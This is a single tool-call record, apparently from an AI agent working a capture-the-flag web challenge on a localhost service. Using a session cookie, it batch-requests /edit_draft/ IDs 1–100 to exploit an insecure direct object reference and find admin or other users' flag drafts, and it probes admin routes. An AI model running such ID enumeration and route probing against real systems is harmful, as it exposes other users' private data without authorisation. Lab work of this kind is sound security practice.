# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"idor_wide_id_scan","params":{"concurrent":5,"exclude-code":"404","fuzztag":true,"headers":{"Cookie":"session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_2aU7w87yjB-.aw7eBw.5RehqfSCxdLc-ZiY7w8o-Lz77As"},"max-body-size":1200,"max-requests":100,"timeout":10,"url":"http://127.0.0.1:5003/edit_draft/{{int(1-100)}}"},"reason":"IDOR 扩大到 100 个 ID 找 admin/其他用户 flag 草稿","tool_name":"do_http_request"},{"identifier":"probe_admin_routes","params":{"fuzztag":true,"headers":{"Cookie":"session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_2aU7w87yjB-.aw7eBw.5RehqfSCxdLc-ZiY7w8o-Lz77As"},"max-requests":12,"timeout":10,"url":"http://127.0.0.1:5003{{params(p)}}","variables":{"p":["/admin/drafts","/admin/dashboard","/admin/posts","/posts","/users","/view_draft/1","/draft/1","/edit_draft","/api/drafts","/flag"]}},"reason":"探测 admin 草稿列表与其它可能路由","tool_name":"do_http_request"}],"identifier":"batch_wide_idor_routes"}
```

